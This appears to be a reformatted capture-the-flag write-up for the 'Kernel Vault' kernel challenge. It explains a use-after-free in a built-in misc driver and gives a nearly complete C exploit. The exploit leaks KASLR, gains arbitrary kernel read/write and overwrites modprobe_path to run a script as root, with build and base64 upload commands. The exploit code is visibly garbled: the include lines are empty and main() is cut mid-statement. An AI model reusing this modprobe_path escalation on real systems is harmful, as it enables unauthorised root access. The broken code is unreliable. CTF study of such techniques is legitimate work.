# PWN#007 — Kernel Vault: a dangling slot in a built-in misc driver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DC03A54C125DCB6C`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: PWN007.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN007.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

PWN#007 — 142 points. Get root inside the VM and read the flag. The handout boots a Linux 6.1.176 kernel under QEMU: init writes the flag to /root/flag.txt (0400 root:root), truncates itself so the flag cannot be recovered from /init, and drops to an unprivileged user shell via su. KASLR is on, SMEP is on, SMAP is off. There are no .ko files in the initramfs, so the vulnerable code is linked directly into vmlinux.

## Concept

PWN#007 — 142 points. Get root inside the VM and read the flag. The handout boots a Linux 6.1.176 kernel under QEMU: init writes the flag to /root/flag.txt (0400 root:root), truncates itself so the flag cannot be recovered from /init, and drops to an unprivileged user shell via su. KASLR is on, SMEP is on, SMAP is off. There are no .ko files in the initramfs, so the vulnerable code is linked directly into vmlinux.

## Objective

Reproduce the documented solution for PWN#007 — Kernel Vault: a dangling slot in a built-in misc driver and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Finding the attack surface
- The ioctl surface
- The bug
- KASLR

## Tools

netcat, file

## Phases

### exploitation: Finding the attack surface

The kernel is not stripped, so the driver falls out of a symbol scan: vault_init is a single misc_register(&vault_dev); the miscdevice at 0xffffffff829cdb40 holds minor = MISC_DYNAMIC_MINOR and name = "vault", so the node is /dev/vault (created by devtmpfs). open and release are no-ops; all of the logic is in vault_ioctl.

**Expected:** $ nm vmlinux | grep -i vault
ffffffff8156ef80 t vault_default_notify
ffffffff8156ef90 t vault_open
ffffffff8156efa0 t vault_ioctl
ffffffff8156f320 t vault_release
ffffffff829cdb40 d vault_dev
ffffffff82283e80 d vault_fops
ffffffff83015093 t vault_init

### analysis: The ioctl surface

Disassembling vault_ioctl recovers six commands and a global 16-entry table: READ and WRITE both reject a request larger than the entry's recorded size, and sizes above 0x7fffffff hit a ud2 in the hardened copy_* helpers. The entry layout is: The callback field is lightly obfuscated with KEY = 0x6f6f56e06f2d7f60: CREATE stores KEY ^ &vault_default_notify and CALL invokes KEY ^ entry->callback. Since vault_default_notify is a no-op returning 0, the CALL path is inert unless the field is overwritt

```c
struct vault_entry {          /* kmalloc-32 */
    u64 callback;   /* 0x00  KEY ^ &vault_default_notify */
    u64 arg;        /* 0x08 */
    u64 size;       /* 0x10  zero-extended from the u32 ioctl argument */
    void *buf;      /* 0x18  kmalloc(size, GFP_KERNEL) */
};
static struct vault_entry *slots[16];   /* 0xffffffff8328c220 */
```

**Expected:** returning 0, the CALL path is inert unless the field is overwritten — which is exactly what the UAF below allows.

### analysis: The bug

DELETE frees both allocations but never clears the table entry: That is a use-after-free (and a double-free, since DELETE can be issued twice) on the 32-byte entry chunk in kmalloc-32. Because CREATE refuses a non-empty slot, the dangling pointer cannot be refreshed — but it does not need to be.

```c
case VAULT_DELETE:
    if (idx > 15) return -EINVAL;
    e = slots[idx];
    if (!e) return -EINVAL;
    kfree(e->buf);
    kfree(e);          /* slots[idx] left dangling */
    return 0;
```

### analysis: KASLR

LEAK copies &vault_ioctl to user space, so the slide is simply leak - 0x56efa0. The two symbols needed afterwards are at fixed offsets from 0xffffffff81000000:

**Expected:** vault_ioctl     0xffffffff8156efa0   (+0x56efa0)
modprobe_path   0xffffffff82851a60   (+0x1851a60)

### exploitation: Exploit

The whole chain is: leak, stage the UAF, point modprobe_path at a shell script, then execute a file with an unknown binary format so the kernel runs the helper as root. Local verification against the handout kernel (repacked initramfs that runs the exploit as user):

```c
#define _GNU_SOURCE
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

#define DEV "/dev/vault"

#define IOCTL_CREATE 0x40085601UL
#define IOCTL_DELETE 0x40045602UL
#define IOCTL_READ   0x40105603UL
#define IOCTL_WRITE  0x40105604UL
#define IOCTL_LEAK   0x80085606UL

#define OFF_VAULT_IOCTL 0x56efa0ULL
#define OFF_MODPROBE    0x1851a60ULL

static int fd = -1;

struct req  { uint32_t idx; uint32_t size; uint64_t ptr; };
struct creq { uint32_t idx; uint32_t size; };

static int vcreate(int idx, uint32_t size) {
    struct creq c; c.idx = idx; c.size = size;
    return ioctl(fd, IOCTL_CREATE, &c);
}
static int vdelete(int idx) {
    uint32_t i = idx;
    return ioctl(fd, IOCTL_DELETE, &i);
}
static int vread(int idx, void *buf, uint32_t size) {
    struct req r; r.idx = idx; r.size = size; r.ptr = (uint64_t)buf;
    return ioctl(fd, IOCTL_READ, &r);
}
static int vwrite(int idx, const void *buf, uint32_t size) {
    struct req r; r.idx = idx; r.size = size; r.ptr = (uint64_t)buf;
    return ioctl(fd, IOCTL_WRITE, &r);
}

/* Overwrite the chunk slot 0 dangles on with a fake vault_entry. */
static void set_fake(uint64_t target) {
    uint64_t fake[4] = { 0, 0, 0x7fffffffULL, target };
    if (vwrite(1, fake, 32) != 0) { perror("vwrite fake"); exit(1); }
}
static void arb_read(uint64_t addr, void *dst, uint32_t n) {
    set_fake(addr);
    if (vread(0, dst, n) != 0) { perror("arb_read"); exit(1); }
}
static void arb_write(uint64_t addr, const void *src, uint32_t n) {
    set_fake(addr);
    if (vwrite(0, src, n) != 0) { perror("arb_write"); exit(1); }
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] uid=%d\n", getuid());

    fd = open(DEV, O_RDWR);
    if (fd  /tmp/flag\nchmod 666 /tmp/flag\n' > /tmp/x");
    chmod("/tmp/x", 0777);

    /* Unknown binary format -> request_module("binfmt-ffff") -> modprobe. */
    int f = open("/tmp/dummy", O_WRONLY | O_CREAT | O_TRUNC, 0777);
    if (f >= 0) { write(f, "\xff\xff\xff\xff", 4); close(f); }
    chmod("/tmp/dummy", 0777);

    pid_t p = fork();
    if (p == 0) {
        char *argv[] = { "/tmp/dummy", NULL };
        char *envp[] = { NULL };
        execve("/tmp/dummy", argv, envp);
        _exit(0);
    }
    int st; waitpid(p, &st, 0);
    sleep(1);

    printf("[*] --- flag ---\n");
    system("cat /tmp/flag 2>/dev/null; cat /root/flag.txt 2>/dev/null");
    printf("\n[*] done, uid=%d\n", getuid());
    return 0;
}
```

**Expected:** [*] uid=1000
[+] vault_ioctl = 0xffffffffa596efa0, base = 0xffffffffa5400000
[+] modprobe_path = 0xffffffffa6c51a60 currently '/sbin/modprobe'
[+] modprobe_path now '/tmp/x'
[*] --- flag ---
<REDACTED_FLAG>
[*] done, uid=1000

### exploitation: Exploit (command 2)

The whole chain is: leak, stage the UAF, point modprobe_path at a shell script, then execute a file with an unknown binary format so the kernel runs the helper as root. Local verification against the handout kernel (repacked initramfs that runs the exploit as user):

```bash
gcc -O2 -static -o exploit exploit.c
```

**Expected:** [*] uid=1000
[+] vault_ioctl = 0xffffffffa596efa0, base = 0xffffffffa5400000
[+] modprobe_path = 0xffffffffa6c51a60 currently '/sbin/modprobe'
[+] modprobe_path now '/tmp/x'
[*] --- flag ---
<REDACTED_FLAG>
[*] done, uid=1000

### analysis: Getting it to the remote

The service hands out a fresh VM per TCP connection, so the payload has to be uploaded and executed inside the same session. To keep the transfer small the same logic was rebuilt without libc (-nostdlib, raw syscall) and shipped gzip+base64 (1.6 KB):

```bash
gcc -Os -static -nostdlib -ffreestanding -fno-builtin -fno-stack-protector \
    -fno-pie -no-pie -o exp exp.c
gzip -9 -c exp | base64 -w76 > exp.b64
```

**Expected:** / $ base64 -d >/tmp/e.gz  /tmp/e; chmod +x /tmp/e; /tmp/e
[*] opened /dev/vault
[+] kernel base leaked
[+] UAF staged
[+] modprobe_path -> /tmp/x
[*] triggering modprobe
[*] flag: <REDACTED_FLAG>
[*] done

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `PWN007.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/PWN007.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
